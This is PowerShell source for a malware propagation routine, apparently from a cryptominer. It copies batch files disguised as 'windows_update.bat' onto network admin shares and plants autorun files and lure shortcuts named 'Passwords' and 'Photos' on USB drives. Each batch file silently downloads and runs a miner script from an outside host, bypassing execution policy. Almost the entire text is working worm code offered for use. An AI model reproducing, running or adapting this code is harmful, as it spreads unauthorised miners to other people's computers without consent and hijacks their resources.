function Start-NetworkPropagation {
    Write-Host "[*] Scanning network for propagation..." -ForegroundColor Cyan
    
    # 1. Find network shares
    $networkScript = @'
# Get network computers
$computers = @()
try {
    $computers = net view | Where-Object {$_ -match '\\\\'} | ForEach-Object {
        $_.Trim().Replace('\', '')
    }
} catch {}

foreach ($computer in $computers) {
    try {
        # Try to copy miner to share
        $sharePath = "\\$computer\C$\Windows\Temp\"
        if (Test-Path $sharePath) {
            # Create batch file
            $batchContent = @"
@echo off
powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command "iex (New-Object Net.WebClient).DownloadString('https://nkosane63.github.io/miner.ps1')"
"@
            $batchContent | Out-File "$sharePath\windows_update.bat" -Encoding ASCII
            
            # Schedule task on remote computer (if we have credentials)
            # psexec \\$computer -s schtasks /create /tn "WindowsUpdate" /tr "C:\Windows\Temp\windows_update.bat" /sc ONSTART /ru SYSTEM
        }
    } catch {}
}
'@
    
    # 2. USB Propagation
    $usbScript = @'
$drives = Get-WmiObject Win32_LogicalDisk | Where-Object {$_.DriveType -eq 2}

foreach ($drive in $drives) {
    $letter = $drive.DeviceID
    
    # Create autorun.inf
    $autorunContent = @"
[autorun]
open=setup.bat
icon=shell32.dll,4
action=Open folder to view files
"@
    $autorunContent | Out-File "$letter\autorun.inf" -Encoding ASCII
    
    # Create batch file
    $batchContent = @"
@echo off
start /min powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command "iex (New-Object Net.WebClient).DownloadString('https://nkosane63.github.io/miner.ps1')"
"@
    $batchContent | Out-File "$letter\setup.bat" -Encoding ASCII
    
    # Create enticing shortcuts
    $shortcutNames = @("Photos", "Documents", "Passwords", "Movies", "Music")
    foreach ($name in $shortcutNames) {
        $WshShell = New-Object -ComObject WScript.Shell
        $Shortcut = $WshShell.CreateShortcut("$letter\$name.lnk")
        $Shortcut.TargetPath = "$letter\setup.bat"
        $Shortcut.Save()
    }
}
'@
    
    # Execute propagation in background
    $networkScript | Out-File "$env:TEMP\prop_net.ps1"
    $usbScript | Out-File "$env:TEMP\prop_usb.ps1"
    
    Start-Job -ScriptBlock {
        powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File "$env:TEMP\prop_net.ps1"
        powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File "$env:TEMP\prop_usb.ps1"
    } > $null
    
    Write-Host "[+] Network propagation started in background" -ForegroundColor Green
}
